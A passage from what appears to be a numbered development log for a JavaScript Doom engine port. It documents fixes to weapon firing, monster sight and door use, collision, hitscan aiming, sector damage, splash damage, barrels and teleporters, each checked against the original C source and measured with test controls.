    **The other half of the same report is geometry and not a defect, and the measurement says so.**
    Over 2,000 tics from the spawn, all 9 hits the player took came from a monster that was drawn
    on screen, 853 to 1,093 units away, inside the 90-degree field. At that range a zombieman is
    about 10 px tall, which is what the original draws too. What made it read as an invisible
    attacker is 398 and this: nothing ever closed the distance, so the only monsters acting were
    the far ones with a clear line.

401. **A weapon fired on a key EVENT where Doom reads a held BUTTON, so a weapon had no rate and a
    direction press stopped the chaingun dead.** `P_PlayerThink` samples
    `cmd->buttons & BT_ATTACK` once a tic (`p_user.c`), and `A_WeaponReady` accepts that sample only
    once the psprite is back in `S_*_READY` (`p_pspr.c:300-348`) — so the state chain IS the
    cooldown and a held button is a STATE, not an event.

    This port called `fireWeapon` from `handleKey`. Two consequences, and neither is visible from
    `fireWeapon`, which was correct throughout:

    - **No rate.** `player.fireTics` was set by every shot and never read to refuse one, so a
      player who mashed the key fired as fast as the keyboard repeats.
    - **The chaingun stops when you move.** `src/wm/winhost.mjs` does not read `event.repeat`, so a
      held key arrives as a stream of presses — and a keyboard auto-repeats only its NEWEST key.
      Press a direction and the stream becomes that direction's, so the burst ends.

    **Measured at the keyboard, in `bench/m37-doom/play.mjs`.** Holding fire for 60 tics with
    nothing else pressed: 15 shots fixed, 60 shipped. The same 60 tics with a direction pressed on
    tic 5: **15 fixed, 6 shipped** — the six tics before the repeats moved. Mashing the pistol every
    tic: 4 fixed (its chain is 4+6+4 = 14 tics, so 60 tics allows 5 at most), 60 shipped.

    **Two controls, because the defect has two halves and one patch cannot be both.**
    `--control no-refire-gate` removes the one gate in `fireWeapon`, and
    `--control fire-on-the-key-event` is the whole of what `git show HEAD:src/bin/doom.mjs` was,
    in three edits. The two are told apart by the RATIO between the chaingun's two readings and
    not by either alone: 60/60 for the gate alone against 60/6 for the shipped world. A control
    declaring only "the rates moved" would not distinguish them.

    **The rig had to be built before any of it was assertable.** 146 clauses were green over all
    four of 398, 399, 400 and this, because every other rig in `bench/m37-doom/` calls an engine
    function and reads what it returned, and each of the four is about the ROUTE from a key to the
    screen. `play.mjs` presses keys instead, and asserts the live loop's own call order against
    `src/bin/doom.mjs`'s text so it cannot drift into measuring a loop nobody runs.

    `A_ReFire`'s placement came with it: `player.refire` is zeroed the moment the button is up and
    incremented per shot, which is what `P_GunShot`'s `accurate = !player->refire` reads, so the
    first shot of a burst is dead-centre and the rest spray. `P_CheckAmmo`'s fallback chain
    (plasma → chaingun → shotgun → pistol → rocket → BFG at >40 cells → fist) came with it too.

402. **`P_CheckSight` has no distance term, and a 2,048-unit cap on it was the second half of "the
    enemies just stand there".** `p_sight.c`'s `P_CheckSight` tests the REJECT table, then
    `P_CrossBSPNode` over the sight line; there is no range check anywhere in it, and
    `P_LookForPlayers` applies none either. This port carried `if (dist > SIGHT_RANGE) return;`,
    so a monster more than 2,048 units away never woke however clear the line.

    E1M1's main courtyard is wider than that, which is why the reader met rows of monsters standing
    still in the open. The line is deleted rather than raised: a cap at any value is a different
    algorithm, and the REJECT table (commit `de1381f`) is the real cheap rejection Doom uses.

403. **Damage must wake a monster, and `P_DamageMobj` does it outside the pain branch.**
    `p_inter.c:755-789`: `target->reactiontime = 0` and `MF_JUSTHIT` are set for every hit, and the
    promotion out of `S_*_STND` happens whether or not `painchance` rolled. A port that woke a
    monster only when it flinched leaves a monster with a bad roll standing still while being shot,
    which is the "enemies I can't kill" report — they were killable, and they never reacted.

404. **A monster with no brakes fires about four times too often.** `A_Chase` (`p_enemy.c:838-927`)
    carries two that this port had neither of: a `MF_JUSTATTACKED` branch that clears the flag,
    calls `P_NewChaseDir` and returns without attacking, and `&& !actor->movecount` on the missile
    gate, so a monster must finish its current leg of movement before shooting again.
    `P_CheckMissileRange`'s `MF_JUSTHIT` clause (`p_enemy.c:534-540`) is the matching release: a
    monster that was just hit answers true at once and shoots back.

405. **`P_CheckMeleeRange` adds the TARGET's radius and not the attacker's.**
    `p_enemy.c:489-503`: `dist = P_AproxDistance(...); if (dist >= MELEERANGE - 20*FRACUNIT +
    pl->info->radius) return false;` — one subtraction of the 20-unit slack and one radius, the
    player's. This port added the attacker's radius as well and applied the slack twice over, so an
    imp reached about 1.5× as far as it should and a reader was hit from outside arm's length.

406. **Every locked door in the episode was locked for ever, because the card the player picked up
    and the card the door read were two different objects.** `P_GiveCard` writes
    `player->cards[]` (`p_inter.c:281`) and `EV_VerticalDoor` reads that same array
    (`p_doors.c:369-410`) — one fact, one place. This port had `collect` write `player.keys` and
    `fireLine` ask `world.keys`, a `Set` **nothing in the tree ever added to**:
    `grep -rn "keys\.add" src bench www` returned nothing. So the pickup printed "Picked up a blue
    keycard." and the door did not move. E1M1 has one blue keycard and four blue-locked lines, and
    none of them is optional.

    The second copy is gone rather than synchronised. A value crossing a boundary is declared once
    and derived on the other side; here it was born drifted, which is the case the rule is for.

    **Two controls, in opposite directions, because one reading cannot see both.**
    `--control no-lock` opens every locked door and moves `lockedRefused`;
    `--control key-on-the-world` restores the world-level set and moves `lockedOpensWithKey`.
    A tree with only the first clause is green in the shipped world.

    **The fixture had to stop writing the door's own copy.** `bench/m37-doom/specials.mjs` set
    `w2.keys = new Set(["blue"])` and asserted the door opened — which is true in a tree where the
    pickup is wired to nothing at all. It now collects `PICKUPS[5]` through the real `collect` and
    presses the door with that player, so the clause spans the boundary the defect lived on.

407. **The deathmatch and skill filter reached monsters only, so E1M1 handed out the deathmatch
    arsenal.** `P_SpawnMapThing` (`p_mobj.c:1014-1053`) drops a thing with `MTF_MULTIPLAYER` and a
    thing outside the skill's bit **before it looks up a type at all**, so an item is filtered by
    exactly the two tests a monster is. This port ran `thingAppears` inside `spawnMobjs`' monster
    branch, below `if (!info) continue;`, so it reached no item: every filtered weapon, powerup and
    ammo box stood in the level and every one was collectable. A player finished the first level
    with the plasma gun and 200 armour.

    **Measured on E1M1 at the default skill: 74 of its things are filtered, and a deathmatch
    thing answers 0 touches where it answered 1.** `--control filter-monsters-only` is the shipped
    world. The clip and stimpack clauses **hold** under it, which is the informative half — both
    fixtures use things that appear at every skill, so 46 clauses about collecting were green over
    a level that was handing out the arsenal.

    The flag is read off the WAD's own bit in the rig and never through `thingAppears`, because
    that function is the subject: a reading derived from the code under test agrees with it in
    every world.

408. **There was no thing-vs-thing collision anywhere, so a player walked through every monster,
    barrel and column — and so did every monster.** `P_CheckPosition` walks the blockmap's THING
    lists before its line lists (`p_map.c:398-432`), and `PIT_CheckThing` (`p_map.c:252-343`) is a
    box of the two radii summed:

        blockdist = thing->radius + tmthing->radius;
        if ( abs(thing->x - tmx) >= blockdist || abs(thing->y - tmy) >= blockdist )
            return true;                       // didn't hit it
        if (thing == tmthing) return true;     // don't clip against self
        ...
        return !(thing->flags & MF_SOLID);

    This port had no thing pass at all, so a corridor of imps was empty floor.

    **`MF_SOLID` was a column nothing in the table carried.** All ten monsters and the barrel were
    missing it. **And 33 other rows disagreed with `info.c` about radius or height** — every corpse
    was 16 where `info.c` says 20, every floor decoration 48, 64 or 108 tall where `info.c` says
    16, and the big tree 108 against 16. The table is now compared row by row against `info.c`'s
    own `mobjinfo` and **0 of 90 rows differ**, by a script that reads the released source rather
    than by eye.

    **A corpse is not solid.** `P_KillMobj` clears `MF_SOLID` (`p_inter.c:694`), so the thing that
    was holding a doorway stops holding it the moment it dies.

    **Three controls, because the pass is wrong in three separable ways.** `--control no-thing-clip`
    is the tree as it shipped and moves the two "does it block" readings; `--control
    a-corpse-stays-solid` lives in `bench/m37-doom/fight.mjs`, which kills a monster for real;
    `--control furniture-without-a-radius` is the fourth species of inert lever, caught here as a
    **live defect in the first draft of this very change**: the solid furniture list held raw
    `level.things` rows, which carry no `radius`, so `blockdist` was `NaN`, every `>=` against it
    was false, and the function fell through to "blocked" **for every position on the map**. An
    engine that refuses everywhere answers a "does it block" clause exactly as a correct one does.
    What separates them is the clause asserting the step BESIDE the thing is still allowed, and
    that is why it is there.

    **Two fixture errors, both of which read as a broken engine.** The subject must stand in clear
    space: E1M1's first column is in a row of them and its first monster is in a squad, so both
    "beside" probes were refused by the neighbour. And the probe must stand on the subject's OWN
    floor — left at the spawn's floor the step rule refuses it with `why: "step"`, a refusal
    nothing to do with the thing test and one a clause reading only `ok` cannot tell apart. In the
    fight rig the probe IS the player, saved and restored, because a separate probe object is
    blocked by the player standing beside the corpse: the player is in Doom's blockmap like
    anything else, which is also why a monster cannot walk through one.

409. **The Doom launcher was filed as a text file, because the Type cell asked what its bytes are
    before asking what the thing is.** `FORMAT_BY_EXT` maps `.desktop` to `DOBJ_TEXT` and its own
    comment says why — *"`DESKTOP_ENTRY_EXT` is the mark and this is what the bytes ARE — two
    separate facts, and a reader of entries wants the first"* — but `kindOf` in `src/bin/files.mjs`
    tested `row.format` above `row.exec`, so every launcher on the desktop reported `text`.

    `APP` is freedesktop's own word: a desktop entry's `Type=` key reads `Application`, abbreviated
    as `DIR`, `PROG` and `LINK` already are. The discriminator is `row.argv`, which `makeRow` sets
    from the parsed entry, so the cell costs no extra read. It sits above `row.link` too: a
    shortcut whose entry parsed is an application however it is stored, while a symlink to a
    location stays a `LINK`.

    **Three clauses, asserted together**, because a cell that answered one word for everything
    satisfies any one of them alone: `doom.desktop` reads `APP`, `note.txt` reads `text`, and
    `logo.rgba` reads `bitmap`. They read `cells.type` — what the program DREW — and not `format`.

    **`bench/m21-files/probe.mjs` could not run at all, and had not been able to for some time.**
    `files.run` is `async`, the rig never awaited it, so every `account` was a Promise and every
    `account.rows` was `undefined`: it threw on its first clause. **No registered check runs it**,
    which is how a rig with 90 expectations stayed broken in the tree. Awaiting it — and the four
    helper arrows that call it — brings all 90 back, and `--prove-failure` inverts all 90 with none
    already failing.

    **`bench/m20-verbs/probe.mjs` was broken the same way, and its fake was hiding two more
    things.** Awaiting it reached code that had never run: `env.fs.symlink is not a function`,
    because the fake filesystem has no link verbs and the Bin's origin record IS a symlink (309) —
    constraint 98's rule, a double gentler than the thing it stands for. And four of its delete
    clauses described the PRE-BIN world, asserting `rmdir`'s ENOTEMPTY over a verb that has been a
    `rename` into the Bin since M21. 99 of 99 now, and all 99 invert.

    **Two rigs, 189 expectations, neither reachable, neither registered.** `audit()` requires a
    registered check per `MILESTONES.md` row; it says nothing about a bench rig that `CLAUDE.md`
    lists as a command. A rig nothing runs is a rig nothing notices breaking.

410. **A grate was drawn before every sprite, so anything behind it was drawn over it — the
    reader's "some objects are see through when it shouldn't be".** `R_StoreWallRange` saves a
    two-sided line's middle texture as `maskedtexturecol` and does not draw it; `R_DrawMasked`
    (`r_things.c:891-894`) draws it **interleaved with the vissprites in depth order**. One behind
    a sprite is rendered first by `R_DrawSprite` (`r_things.c:802-806`) and the sprite lands on
    top; one in front is left for the tail loop and draws over the sprite.

    This port drew it inline, in the wall pass, so every sprite afterwards covered it. Episode one
    carries 246 such lines — E1M1's `AQMETL21`, E1M5 and E1M7's `MIDBARS3`, E1M9's `SMGLASS1`.

    **The picture cannot be read for this, and that is why the reading is WHEN.** The two orders
    write the same pixels and differ only where a sprite happens to overlap a grate; every other
    pixel of both frames is identical. So `renderFrame`'s stats count each masked seg by when it
    drew — `maskedEarly` behind a sprite, `maskedLate` in the tail — and a seg drawn during the
    wall pass appears in neither. Measured over episode one with the live mobjs at eight headings:
    **48 late, 22 early, 39,378 masked pixels**, and both arms are asserted so neither is
    structurally untested.

    `maskedPixels` is the separate question of whether deferring the draw dropped the texture
    altogether, which is this change's own plausible failure.

    **The control had to be one edit that is really the shipped world.** Adding the inline draw
    alone paints the grate TWICE: `wallPixels` moves and `maskedPixels` holds, so the control
    reaches its subject and reports the wrong thing. It therefore draws inline AND leaves the
    column unrecorded, taking `maskedPixels` 39,378 → 0 while `maskedSegs`, `maskedEarly` and
    `maskedLate` all hold — the seg is still visited in depth order, and only where its pixels were
    written has changed. **`wallPixels` holds and `distinctIndices` moves**, which looks
    contradictory and is the measurement: over E1M1's first frame the inline draw writes the same
    COUNT of pixels and the gun then paints over some of them. A declaration naming `wallPixels`
    was refused by the gate for exactly that reason.

    **Still owed on the same code path:** a masked middle texture tiles vertically here, where
    `R_RenderMaskedSegRange` clips the column to the texture's own height and does not repeat it.
    A tall opening therefore shows a stack of grates where the original shows one.

411. **A monster behind a shut door ran on the spot for ever: `P_Move`'s tail was missing, so a
    refused step opened nothing.** `P_Move` (`p_enemy.c:272-333`) does not simply report a failed
    `P_TryMove`. When the step is refused it asks whether the box crossed any special line, and if
    it did, it clears `movedir` and fires each of them backwards through the list:

        if (!numspechit) return false;
        actor->movedir = DI_NODIR;
        good = false;
        while (numspechit--) {
            ld = spechit[numspechit];
            if (P_UseSpecialLine (actor, ld, 0)) good = true;
        }
        return good;

    This is the whole of how a monster gets through a door in Doom, and the port had none of it.
    `checkPosition` discarded the special lines it walked past, so a zombie behind E1M1's first
    door chose a direction, was refused, chose another, and never arrived. A reader meets that as a
    level whose monsters stay where they spawned — which is the third of the three reports behind
    this run, and the one that survived 407 and 408.

    `checkPosition` now collects `spechit`, `tryMove` carries it on every refusal, and `stepDir`
    carries the tail above. **`moveDir` is cleared whether or not a door opened**, which is the
    original's own behaviour and not an oversight: the step did not happen, so the direction must be
    re-chosen rather than retried against a door that is still shut. A `true` return means
    "something happened", never "the monster moved".

    **`P_UseSpecialLine`'s two non-player tests are the gate, in its order** (`p_switch.c:299-316`).
    The secret flag first: a line carrying `ML_SECRET` (`doomdata.h:126`) is refused to anything
    without a player, so a monster cannot walk a reader's secret door open from the other side.
    Episode one hides five such manual doors — one on E1M1, three on E1M3, one on E1M6 — so this is
    a live refusal and not a theoretical one. Then an allowlist of four manual doors: 1, 32, 33 and
    34. Only row 1 carries `monster` here, because 32/33/34 are the manual KEY doors and
    `fireLine`'s `row.key` test refuses them anyway; the outcomes agree and the two differ by one
    tic, since the original's `P_UseSpecialLine` answers `true` for a monster at a locked manual
    door and `A_Chase` therefore waits a tic before re-choosing. Not modelled, and stated here
    rather than left to be rediscovered.

    **Measured on E1M1 with a real monster out of `world.mobjs`, driven through `stepDir`: 19 of
    the 20 manual doors reachable, 18 opened, and the one refused is the secret one.** The control
    `no-spechit` is the tree as it shipped and takes that 18 to 0.

    **The informative half is what the control leaves alone.** `monsterMayOpenDR` — the clause
    asserting that `fireLine` accepts a monster at a DR door — holds at 1 in both worlds. It was
    green for the whole milestone over an engine in which no monster had ever opened a door,
    because it reached `fireLine` directly and the mover was never the subject. The same shape as
    399: a clause that calls the inner function proves the inner function.

    The probe drives a **real monster** and not a mobj-shaped literal, because `stepDir` reads
    `info.speed`, the radius, the height and the dropoff flag, and a literal is a second definition
    of a monster that agrees with the engine until one of them changes. **The standoff is the
    nearest of three** and that is load-bearing: a zombie's speed is 8 and its radius 20, so a spot
    40 units out leaves the box 12 short of the line after one step and the door is never touched —
    a clause standing too far away holds in both worlds.

412. **A hitscan had no `z`: every bullet was level, so a monster on a ledge was shot through the
    wall beneath it and a monster in a pit shot back as though it were standing alongside.**
    `P_LineAttack` is two passes and the port had neither. `P_AimLineAttack` (`p_map.c:1018-1051`)
    opens a slope window of `+/- 100*FRACUNIT/160`, narrows it at every two-sided line it crosses,
    and sets `aimslope` to the midpoint of the first thing that fits — that is Doom's auto-aim.
    `PTR_ShootTraverse` (`p_map.c:899-1012`) then fires at that one slope: a two-sided line is a
    wall for THIS shot only when the slope misses its opening at that line's distance, and a thing
    is hit only when the slope falls between its bottom and top as seen from the muzzle.

    The port resolved every wall first, shortened the ray, and then took the nearest thing within
    its radius of the line. Horizontally that is right. Vertically it does not exist, so a thing's
    floor made no difference to whether a bullet reached it and a line either blocked every shot or
    none.

    **`shootz` is `t1->z + (t1->height>>1) + 8` and NOT the view height** (`p_map.c:1027`). The eye
    the renderer draws from is 41 units up; the muzzle is 36. Five units of difference changes
    which monsters are hit by nothing measurable over three maps —
    `--control eye-at-the-view-height`
    moves 3 of 243 across the level/off-level line and no hit count by more than 3 — so the only
    thing that can catch it is a clause reading the figure itself.

    **The intercepts are sorted by distance and lines and things interleave.** Resolving every wall
    and then searching cannot express "the shot passed over the step and hit the imp behind it",
    because whether the step is a wall depends on the slope at the step's own distance.

    **A monster's bullet is `P_LineAttack` too, and that is the second half of "I am being shot by
    enemies I cannot see".** `attackPlayer` stood on `sightBetween3D` plus a hand-rolled "does the
    ray pass within the player's radius" test — the horizontal half of `A_PosAttack` with the
    vertical half absent, and with nothing in the way able to stop the bullet, not even another
    monster. A sight line between two eye points says nothing about whether a bullet at a given
    slope clears the geometry between them. The player is therefore an intercept like any other
    thing: leaving it out of the list makes every monster's bullet a miss.

    **`A_SPosAttack` fires three traces and not one.** `rollDamage` sums a row's `shots` into one
    figure, which is right for a claw and wrong for a shotgun guy — three bullets that can hit three
    different things cannot be one trace carrying their total.

    **Measured over E1M1, E1M3 and E1M5, every live monster approached from a standable spot with a
    sight line and shot twice, once level and once at `P_BulletSlope`'s aim: 220 monsters span the
    shooter's eye and 209 are hit by both; 23 are clear of it and 0 are hit by a level shot, 8 by an
    aimed one.** The remaining 15 are correctly unshootable — Doom's aim window is `+/- 100/160` and
    its auto-aim reaches 1024 units, so a thing high above at range cannot be shot at all.

    **Three declarations on one control were wrong before the gate settled them**, and each is a
    different mistake. `eye-at-the-view-height` was declared as moving its figure ALONE, on the
    reasoning that 5 units cannot change a hit count; it moves five more readings, because the test
    is whether the eye is inside the body and a body's top edge is exactly where 5 units decides.
    `wall-after-thing`'s needle stopped existing, and its replacement moves the slope sweep in the
    direction that reads backwards until the mechanism is named: hits go DOWN, because a farther
    monster absorbs the bullet, so "hit something" and "hit the thing aimed at" are two readings and
    only the second sees it. And `every-line-passes` was first pointed at the one-sided test, where
    **the malformed-line guard added in the same change refused the input before the gate under test
    could run** — `CLAUDE.md`'s fifth species, a control that reached nothing and reported green.
    Pointing it at the decision instead takes `raysHitAWall` 64 → 0.

    That guard is itself the control's finding: a line FLAGGED two-sided with no back side
    dereferenced `sides[-1]`. `P_LineOpening` guards exactly that case and `PTR_ShootTraverse`
    cannot reach it, because a well-formed WAD never sets the flag without the side — Freedoom's
    episode one has 0 of them. It is guarded here because the engine reads a third party's bytes,
    so a malformed map must be a refusal and never an exception.

    **Still owed on this path:** `P_ShootSpecialLine`, so a shootable switch cannot be shot; the
    puff and blood mobjs; `P_DamageMobj`'s target switching, so a monster hit by another monster's
    bullet does not turn on it; and `PIT_AddThingIntercepts`' box-diagonal test, which is wider than
    a radius on the diagonals and narrower on the axes — a separate change with its own measurement.

413. **A sector's `special` was read nowhere, so E1M1's nukage was decoration and its four secrets
    were never counted.** `P_PlayerInSpecialSector` (`p_spec.c:1009-1071`) is called from
    `P_PlayerThink` for any sector carrying a special (`p_user.c:274-275`), and it is what makes a
    floor hurt, what counts a secret, and what ends E1M8. Over episode one that is 55 hellslime
    sectors, 33 nukage, 9 super-hellslime and 41 secrets.

    Three details are the mechanism and each has a plausible wrong reading that is drawn
    identically.

    **The cadence is `if (!(leveltime & 0x1f))` — one tic in 32, not every tic.** Reading it as
    per-tic is 32× the damage, which kills a full-health player in a nukage pool in under three
    seconds; reading it as a timer the player carries would give each pool its own phase, where the
    phase is the LEVEL's. Measured: 64 tics on E1M1's sector 23 is exactly two bites of 5, taking
    100 health to 90.

    **The test is standing ON the floor** — `if (player->mo->z != sector->floorheight) return;` — so
    a player on a lift above the slime takes nothing. The check runs AFTER the loop's floor re-read,
    matching `P_PlayerThink`'s own order; asking it before answers about the sector the player has
    left.

    **A secret clears its own special**, which is what stops it counting twice. The sector is
    edited, so a second visit finds an ordinary floor. Without it the tally rises every tic a reader
    stands in the room — a number that moves and means nothing, which is harder to see than a number
    that is absent.

    **`P_SpawnSpecials`' clearing pass had to come with it, and that is not an extra.** Every light
    spawner ends with `sector->special = 0` and the comment "nothing special about it during
    gameplay" — `P_SpawnLightFlash` (`p_lights.c:129`), `P_SpawnStrobeFlash` (`:203`),
    `P_SpawnGlowingLight` (`:355`), `P_SpawnFireFlicker` (`:74`) — with case 4 putting its own back,
    because a strobe-hurt floor is both a light and a damage sector. That clearing is why
    `P_PlayerInSpecialSector`'s `default: I_Error` is unreachable in the original: by the time a
    player walks anywhere, only 4, 5, 7, 9, 11 and 16 are left on a sector. The lights are not built
    here, but the STATE the game runs in is still the state after the spawn, so without the pass a
    reader meets an unmapped special in every flickering-light room. Measured across the episode:
    0 unknown specials after the pass, and `--control lights-keep-their-special` is the world
    without it. The light specials are LISTED and not inferred from "what this port does not
    implement" — the two are different lists, and the second one grows when a light is built.

    The original's `default:` is `I_Error`. Here an unknown special is counted on
    `stats.unknownSectorSpecials` and ignored: this engine reads a third party's bytes, so an
    unmapped sector special must not take the session down.

    **Still owed:** `pw_ironfeet`. The radiation suit is collected and inert (`PICKUPS`), so the
    suit branch is transcribed and always false. Wiring it up is one assignment rather than a
    rediscovery of this function, which is why the branch is present rather than dropped.

414. **`splash: 128` sat on the rocket's row and nothing read it, so a rocket was a bullet that
    took a while to arrive.** `P_RadiusAttack` and `PIT_RadiusAttack` (`p_map.c:1164-1216`) are
    reached from `A_Explode`, which `info.c` hangs off the FIRST frame of the explosion chain
    (`S_EXPLODE1`, `info.c:263`) — so the splash lands on the tic the explosion is drawn, not on
    impact, and a missile whose death chain is skipped does no splash at all.

    Three details are the mechanism and each changes the answer:

    **The distance is Chebyshev, not Euclidean.** `dist = dx>dy ? dx : dy` over the absolute deltas,
    so the blast is a SQUARE. A thing 90 units out on both axes is 90 away by this measure and 127
    by Euclid — 38 damage against 1. A circle is the plausible wrong reading and nothing on screen
    shows the shape of a blast, so only a clause probing the diagonal can see it.

    **The thing's own radius comes off the distance**, so a wide thing is hit harder than a narrow
    one at the same centre distance.

    **The radius IS the damage.** `if (dist >= bombdamage) return true;` — there is no separate
    range
    figure, which is why the falloff is linear with no constant anywhere. Measured against a monster
    at five Chebyshev distances: 128, 96, 64, 1, 0 at 0, 32, 64, 127 and 128 units from its edge.
    Five points and not one, because any wrong reading of `damage - dist` is a different straight
    line and one point cannot tell two lines apart.

    The sight test is `P_CheckSight (thing, bombspot)` with the original's own comment "must be in
    direct path", so a blast does not go round a corner. Asserted over every pair of live monsters
    inside the square across episode one: 1,395 pairs, damage taken agrees with the sight line in
    all 1,395, and 253 are spared for having none. **The episode and not E1M1**, because no pair on
    E1M1 is both inside 128 units and out of sight of each other — that conjunct could never fire
    there, and a clause asserting only that sight agrees holds trivially in a map where everything
    has sight.

    The Cyberdemon and the Spider Mastermind take none of it. Neither appears in episode one, so no
    clause asserts that branch rather than one being written that reads 0 in every world.

    **Two fixture errors, each reading as an engine defect.** The bomb spot was built with the
    subject's `z` and sector rather than the bomb's, and since `PIT_RadiusAttack` ends in
    `P_CheckSight` that is a spot with the wrong sight line — two of eight pairs disagreed with
    their own sight test, which looks exactly like a blast going round a corner. And the sweep left
    its damage in place: a blast hurts its neighbours, so monsters died as the sweep measured and
    `splashInRange` — the rig's OWN count of pairs — moved in all three controls, including one
    that cannot change a count of pairs. A denominator must be a function of the map and nothing
    else.

    **Three control needles had gone stale and were only found by sweeping every control after an
    unrelated change to the same file.** `corpse-stays-solid`'s `mo.solid = false;` became ambiguous
    when 408 added an identical line in `P_KillMobj`, so it had been refusing its run since then;
    `spawn-every-thing`'s `continue` stopped existing at 407, when a filtered thing started being
    MARKED rather than skipped; and `no-step-limit`'s line gained `, spechit` at 411. All three fail
    loudly rather than quietly, which is the design working — but none of them is exercised by the
    change that broke it. **Every control in a rig is re-run after any change to its subject file,
    not only the controls the change is about.**

415. **A barrel was scenery, so the 96 of them across episode one were obstacles rather than
    weapons.** `MT_BARREL` (`info.c:1888-1912`) is `MF_SOLID|MF_SHOOTABLE|MF_NOBLOOD` with 20 hit
    points, a radius of 10 and a height of 42 — a mobj. It sat in `world.solids`, the map's
    immovable furniture, so it could not be shot and could not be killed. A reader who shoots a
    barrel expects the room to go up.

    **Every behavioural state in its row is `S_NULL`** — no see state, no pain state, no melee, no
    missile, speed 0 — which is why it carries `mon: false` and `setPhase`/`runMobjTic` return no
    action for it. `look` and `chase` returned for a barrel would hand `P_LookForPlayers` one to
    hunt with.

    **The death chain is `info.c:944-948`, and the delay in it is the mechanism:**

        {SPR_BEXP,32768, 5,{NULL},     S_BEXP2}
        {SPR_BEXP,32769, 5,{A_Scream}, S_BEXP3}
        {SPR_BEXP,32770, 5,{NULL},     S_BEXP4}
        {SPR_BEXP,32771,10,{A_Explode},S_BEXP5}
        {SPR_BEXP,32772,10,{NULL},     S_NULL}

    `A_Explode` is on the FOURTH frame, so 15 tics pass between a barrel dying and its blast — which
    is what makes a row of them go up one after another rather than together. Measured: the blast
    lands on tic 14 after the kill, and one shot into E1M1's cluster sets off 3. An engine that
    detonates on death is identical in a screenshot, which is why `--control barrel-blows-on-death`
    exists.

    `deathChain` is an optional field written as `info.c`'s own `[letter, tics, action]` rows — the
    shape `atk` already uses, walked by the same code. A monster's death is five frames of one
    length with its scream and `A_Fall` at fixed steps, which two fields say; a barrel's is
    `5,5,5,10,10` with an action on the fourth. `A_Fall` is absent from the chain and the barrel
    still stops blocking, because `P_KillMobj` clears `MF_SOLID` for anything it kills
    (`p_inter.c:694`).

    **`BEXP` was not in the shipped WAD.** `scripts/trimwad.mjs` discovers sprites from what the
    maps
    PLACE, so `BAR1` was kept and the explosion was not — the same shape as `MISL` and `PUFF`, which
    is why `CARRIED_SPRITES` exists. A sprite reached only through a state chain has to be named.
    Its frames are `32768|n`, so the explosion is fullbright: `deathFull` carries that per row
    rather than being inferred from having a `deathSpr`, which would be two facts in one field.

    **The `solids` filter now asks `MONSTERS` and not a flag on the sprite row**, because two tables
    saying which things are furniture is how a barrel ends up solid twice — once as scenery and once
    as a mobj.

    **`world.mobjs` stopped being a list of monsters, and three rigs assumed it was.** Two clauses
    in
    `bench/m37-doom/fight.mjs` went red at once over a correct engine: the slope sweep, because a
    42-tall barrel is not a 56-tall imp, and the behind-the-back clause, because a barrel never
    wakes. `bench/m37-doom/move.mjs`'s `liveMonsters` and its clear-space candidate changed meaning
    without any clause going red at all. Every reading whose subject is a monster now asks for one
    through a single `monstersOf`; the splash sweep deliberately does not filter, because a blast
    hits a barrel.

    **A control may now be several edits.** `barrels-are-scenery` needs two — the barrel left in
    `solids` AND kept out of `spawnMobjs` — and doing only the first leaves it solid in both lists,
    which moves one reading and reports a world that never existed. Each needle is still required to
    match exactly once.

    **`barrelHasAI` was declared as moving and holds at 0 in both worlds**: with no barrel there is
    no object to read it off, so 0 means "no AI" in one world and "no barrel" in the other. A
    reading whose absent case and whose negative case are the same value cannot be a control's
    subject.

416. **Episode one has 31 teleporters and this engine had none, so `fireLine` answered
    `unimplemented` for the most-used line special in the whole episode.** Special 97 alone appears
    23 times across E1M2, E1M4, E1M6 and E1M7 — more than any other special the engine lacked — and
    a reader meets it as a pad they stand on while nothing happens. On E1M4, where 15 of the 31 are,
    the level is not finishable without them.

    `EV_Teleport` (`p_telept.c:45-126`) is the one special that moves a THING rather than a sector,
    which is why nothing above it reached it: every other row in `LINE_SPECIALS` names a verb on a
    sector and resolves its target through `targetsOf`. A teleporter's tag names where the
    DESTINATION MARKER stands, so a row declaring `tag` would be refused outright on a map whose
    destination sector carries no other special. The row's target is `none` and the branch sits
    above `targetsOf`.

    **The destination is an `MT_TELEPORTMAN` and not a sector.** The scan is the original's two
    nested loops — sectors in table order, then things in spawn order — so a tag matching two
    sectors sends a thing to the lower-numbered one. Taking the sector instead still fires, still
    moves the reader, and lands them where no mapper put a pad;
    `bench/m37-doom/specials.mjs --control teleport-ignores-the-tag` is the world where every
    teleporter on a map goes to the same place, and it moves 11 readings while the count of
    teleports does not budge.

    **`side === 1` is the refusal, and without it every pad is a trap.** `EV_Teleport`'s own comment
    is "Don't teleport if hit back of line, so you can get out of teleporter": a reader arriving on
    the destination pad crosses the line again on the way off it, and from the back it must do
    nothing. That is the whole reason `fireLine` grew a `side` parameter. Measured: all 31 fire
    from the front and 0 from the back; under `--control teleport-ignores-the-side` every one fires
    from either side and nothing is raised anywhere.

    **The side a crossing carries is the side the thing came FROM, and a press carries the side it
    is on NOW.** `P_TryMove` computes `oldside` before the move and hands THAT to
    `P_CrossSpecialLine` (`p_map.c:505-512`); `P_UseLines` reads the user's current side
    (`p_map.c:943-947`). Two questions, and only one call site has a "from". `P_Move`'s spechit
    tail passes a literal 0 (`p_enemy.c:321`), so a monster working a door never gets the back-side
    refusal at all.

    **A monster crosses walk-over specials too, and this port had no route for it.** `P_TryMove`
    calls `P_CrossSpecialLine` for every thing, and `P_CrossSpecialLine`'s own allowlist for a
    non-player is {39, 97, 125, 126, 4, 10, 88} — the teleporters, the raise door and the two lifts
    (`p_spec.c:166-208`). Those are exactly the seven WALK rows already carrying `monster: true`, so
    the gate was in the table and the call was missing: the four 125s and four 126s of this episode
    were rows no code path could reach. The cross is in `stepDir` and NOT in `tryMove`, where the
    original has it, because the player reaches `tryMove` through `slideMove` up to three times for
    one move and crossing from there fires a line once per attempt. Two movers, two call sites.
    Every reading taken through `fireLine` holds in a tree with no monster crossing at all, which
    is why `--control monsters-never-cross` drives a real monster through `stepDir`.

    **The stomp is two behaviours and not one.** `PIT_StompThing` (`p_map.c:81-107`) has a PLAYER
    kill whatever is standing on the pad for 10,000 and a MONSTER's teleport REFUSED instead —
    "monsters don't stomp things except on boss level", which is map 30 and not in this episode.
    One of the 31 answers `occupied` and it is correct: E1M7 line 94's pad already has a monster on
    it. Counted apart as `teleportMonsterFoundThePadOccupied`, because "30 of 31 went" with no
    reason attached hides a refusal for any other cause.

    **`P_TeleportMove` consults no lines at all.** Floor and ceiling come from the destination
    subsector, so a teleport lands a thing somewhere it could not have walked into — which is the
    point of one. Running the ordinary `checkPosition` there would refuse a destination in a doorway
    or hard against a wall, and those are where mappers put them.

